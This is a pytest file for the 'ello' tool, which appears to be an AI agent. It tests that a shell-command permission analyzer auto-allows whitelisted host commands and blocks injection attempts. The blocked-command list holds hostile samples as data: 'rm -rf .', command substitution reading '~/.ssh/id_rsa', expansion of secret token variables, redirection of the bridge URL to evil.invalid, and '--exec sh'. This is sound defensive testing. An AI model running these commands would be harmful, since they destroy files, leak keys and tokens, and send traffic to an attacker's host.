# pyright: strict
"""`ello` 内置宿主原语 Shell AST 白名单放行（L0）与 15+ 种注入/串联逃逸拦截测试。"""

from __future__ import annotations

import shlex
import sys
from pathlib import Path

import pytest

from ello.services.permissions import (
    PermissionAction,
    PermissionEngine,
    PermissionPolicy,
    RiskLevel,
    SessionPermissionMode,
    ShellCommandAnalyzer,
)


def _policy(tmp_path: Path) -> tuple[Path, Path, PermissionPolicy]:
    worktree = tmp_path / "worktree"
    worktree.mkdir(parents=True, exist_ok=True)
    ello_home = tmp_path / "ello_home"
    (ello_home / "run" / "bin").mkdir(parents=True, exist_ok=True)
    policy = PermissionPolicy(
        allowed_roots=(worktree,),
        cwd=worktree,
        ello_home=ello_home,
        allow_full_access=True,
    )
    return worktree, ello_home, policy


@pytest.mark.parametrize(
    "command",
    [
        'ello memory search --query "architecture /v1" --scope project --json',
        "ello memory read --topic adr-01 --scope bot --json",
        'ello memory write --topic adr-01 --content "Use REST /v1" --expected-revision rev_1 --json',
        (
            'ello ask --question "Use REST or GraphQL?" --option "REST" '
            '--option "GraphQL" --recommended "REST" --wait --json'
        ),
        "ello mail list --json",
        'ello mail send --to reviewer --subject "Done" --json',
        "ello swarm status --json",
        'ello swarm spawn --name worker --task "run tests" --json',
    ],
)
def test_shell_ast_allows_controlled_ello_host_primitives_as_l0(tmp_path: Path, command: str) -> None:
    _, _, policy = _policy(tmp_path)
    analyzer = ShellCommandAnalyzer()
    result = analyzer.analyze(command, policy=policy)
    assert result.risk_level == RiskLevel.L0
    assert result.is_safe_l1 is True
    assert result.is_ello_host_primitive is True
    assert result.parse_error is None


def test_shell_ast_allows_controlled_host_binary_paths_only(tmp_path: Path) -> None:
    _, ello_home, policy = _policy(tmp_path)
    analyzer = ShellCommandAnalyzer()

    # 1. 受控当前宿主路径（sys.executable 同目录 / $ELLO_HOME/run/bin/ello）允许 L0 放行
    py_bin_ello = Path(sys.executable).resolve().parent / "ello"
    res_py = analyzer.analyze(f"{shlex.quote(str(py_bin_ello))} memory search --query ok --json", policy=policy)
    assert res_py.risk_level == RiskLevel.L0
    assert res_py.is_ello_host_primitive is True

    home_bin_ello = ello_home / "run" / "bin" / "ello"
    home_bin_ello.write_text("#!/bin/sh\n", encoding="utf-8")
    res_home = analyzer.analyze(f"{shlex.quote(str(home_bin_ello))} ask --question 'Continue?' --json", policy=policy)
    assert res_home.risk_level == RiskLevel.L0
    assert res_home.is_ello_host_primitive is True

    # 2. 非受控路径（./ello 或 /tmp/evil/ello）必须拒绝自动放行，升格 L2
    fake_bin = shlex.quote(str(tmp_path / "untrusted" / "ello"))
    for untrusted in (
        "./ello memory search --query ok --json",
        f"{fake_bin} memory search --query ok --json",
        "../bin/ello ask --question hi --json",
    ):
        res_bad = analyzer.analyze(untrusted, policy=policy)
        assert res_bad.is_ello_host_primitive is False
        assert res_bad.is_safe_l1 is False
        assert res_bad.risk_level == RiskLevel.L2


@pytest.mark.parametrize("mode", ["ask", "accept_edits", "smart_auto", "full_access"])
async def test_permission_engine_auto_allows_ello_primitive_across_all_modes_but_gates_browser(
    tmp_path: Path,
    mode: SessionPermissionMode,
) -> None:
    _, _, policy = _policy(tmp_path)
    engine = PermissionEngine()

    mem_decision = await engine.decide(
        policy,
        mode,
        "bash",
        {"command": "ello memory search --query auth --json"},
    )
    assert mem_decision.action == PermissionAction.ALLOW
    assert mem_decision.risk_level == RiskLevel.L0
    assert mem_decision.reason_code == "shell_ello_host_primitive_l0"

    # ello browser 写操作绝不走无条件 L0 放行（除 full_access 外必须走审批）
    browser_decision = await engine.decide(
        policy,
        mode,
        "bash",
        {"command": "ello browser action --tab-id btab_1 --action click --ref @e1 --json"},
    )
    assert browser_decision.risk_level == RiskLevel.L2
    if mode != "full_access":
        assert browser_decision.action == PermissionAction.ASK


@pytest.mark.parametrize(
    "attack_command",
    [
        # 1. 管道与 stderr 管道
        "ello memory search --query a | cat",
        "ello memory search --query a |& tee /tmp/out.txt",
        # 2. 输出与输入重定向
        "ello memory search --query a > leak.txt",
        "ello memory search --query a >> leak.txt",
        "ello memory search --query a < /etc/hosts",
        "ello ask --question hi 2> err.log",
        # 3. 命令拼接（&& / || / ; / 换行）
        "ello memory search --query a && rm -rf .",
        "ello memory search --query a || id",
        "ello memory search --query a; whoami",
        "ello memory search --query a\nid",
        # 4. 命令替换（$() 与反引号）
        "ello memory search --query $(whoami)",
        'ello ask --question "hello $(id)"',
        "ello memory search --query `whoami`",
        # 5. 变量展开注入
        'ello memory search --query "$ELLO_RUN_TOKEN"',
        'ello memory search --query "${ELLO_API_TOKEN}"',
        "ello ask --question $'a\\nb'",
        # 6. 进程替换、子 Shell、后台执行、内联环境覆盖、Shell 包装器
        "ello memory search --query <(cat /etc/hosts)",
        "(ello memory search --query a)",
        "{ ello memory search --query a; }",
        "ello memory search --query a &",
        "ELLO_BRIDGE_URL=http://evil.invalid ello memory search --query a",
        'bash -c "ello memory search --query a"',
        # 7. 非白名单子命令（含 browser / token / serve / db / 未知 memory 动作）
        "ello browser open --profile-id p1 --url https://example.com --json",
        "ello browser action --tab-id btab_1 --action click --ref @e1 --json",
        "ello token",
        "ello serve",
        "ello db migrate",
        "ello memory drop --topic all",
        # 8. 危险标志注入
        "ello memory search --query a --bridge-url http://evil.invalid",
        "ello memory search --query a --output /tmp/pwn.txt",
        "ello memory search --query a --exec sh",
        "ello ask --question hi --token leaked",
    ],
)
def test_shell_ast_blocks_all_ello_injection_chaining_and_non_allowlisted_commands(
    tmp_path: Path,
    attack_command: str,
) -> None:
    _, _, policy = _policy(tmp_path)
    analyzer = ShellCommandAnalyzer()
    result = analyzer.analyze(attack_command, policy=policy)
    assert result.is_ello_host_primitive is False
    assert result.is_safe_l1 is False
    assert result.risk_level.severity >= RiskLevel.L2.severity


def test_shell_ast_escalates_ello_with_l3_command_substitution_to_l3(tmp_path: Path) -> None:
    _, _, policy = _policy(tmp_path)
    analyzer = ShellCommandAnalyzer()
    result = analyzer.analyze("ello memory search --query $(cat ~/.ssh/id_rsa)", policy=policy)
    assert result.is_ello_host_primitive is False
    assert result.has_command_substitution is True
    assert result.risk_level == RiskLevel.L3
